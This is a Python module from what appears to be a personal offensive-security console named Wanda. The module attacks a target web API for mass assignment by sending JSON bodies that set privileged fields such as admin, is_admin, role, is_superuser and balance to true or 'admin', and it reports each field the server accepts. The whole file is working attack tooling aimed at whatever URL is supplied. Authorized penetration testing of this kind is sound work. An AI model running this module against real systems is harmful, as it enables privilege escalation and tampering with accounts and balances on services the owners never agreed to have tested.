# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/api_mass_assign.py — NEW FILE. API mass assignment in JSON.
import urllib.parse
import json
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "api_mass_assign",
    "category": "web",
    "description": "API mass assignment — JSON body privileged fields",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "METHOD": "POST",
    "BASE_FIELDS": "username,email,password,name",
    "EXTRA_FIELDS": "admin,is_admin,role,roles,is_staff,is_superuser,verified,approved,active,balance,credits,level,access_level,permissions,type,user_type,account_type",
}
REQUIRED = ["TARGET"]


def _test(client, target, method, payload):
    try:
        if method == "POST":
            r = client.post(target, json_body=payload)
        elif method == "PUT":
            r = client.put(target, json_body=payload)
        elif method == "PATCH":
            r = client.request("PATCH", target, json_body=payload)
        else:
            return None
        if not r.ok:
            return None
        return {"status": r.status, "body": r.body or "", "size": len(r.body or "")}
    except Exception:
        return None


def run(options, findings=None):
    target = options["TARGET"].strip()
    method = options.get("METHOD", "POST").upper()
    base_fields = [f.strip() for f in options.get("BASE_FIELDS", "").split(",") if f.strip()]
    extra_fields = [f.strip() for f in options.get("EXTRA_FIELDS", "").split(",") if f.strip()]

    client = get_client(findings.workspace if findings else "default")
    module("API MASS ASSIGNMENT")
    info(f"Target: {target}")
    info(f"Method: {method}")
    info(f"Base fields: {', '.join(base_fields[:5])}")
    info(f"Testing {len(extra_fields)} extra fields")

    divider()
    hits = 0
    for extra in extra_fields:
        payload = {f: f"wanda_test_{f}" for f in base_fields}
        payload[extra] = True  # try boolean first

        res = _test(client, target, method, payload)
        if not res:
            continue

        body = res["body"].lower()
        if extra.lower() in body and "true" in body:
            found(f"MASS ASSIGNMENT: '{extra}' = true accepted")
            hits += 1
            if findings:
                findings.add_vuln({
                    "type": "api_mass_assignment",
                    "url": target,
                    "detail": f"extra field {extra}=true",
                }, severity="HIGH")
            continue

        # try string value
        payload[extra] = "admin"
        res2 = _test(client, target, method, payload)
        if res2:
            body2 = res2["body"].lower()
            if extra.lower() in body2 and "admin" in body2:
                found(f"MASS ASSIGNMENT: '{extra}' = admin accepted")
                hits += 1
                if findings:
                    findings.add_vuln({
                        "type": "api_mass_assignment",
                        "url": target,
                        "detail": f"extra field {extra}=admin",
                    }, severity="HIGH")
        time.sleep(0.2)

    divider()
    if hits:
        success(f"API mass assignment — {hits} field(s) accepted")
    else:
        info("API mass assignment — no extra field accepted")
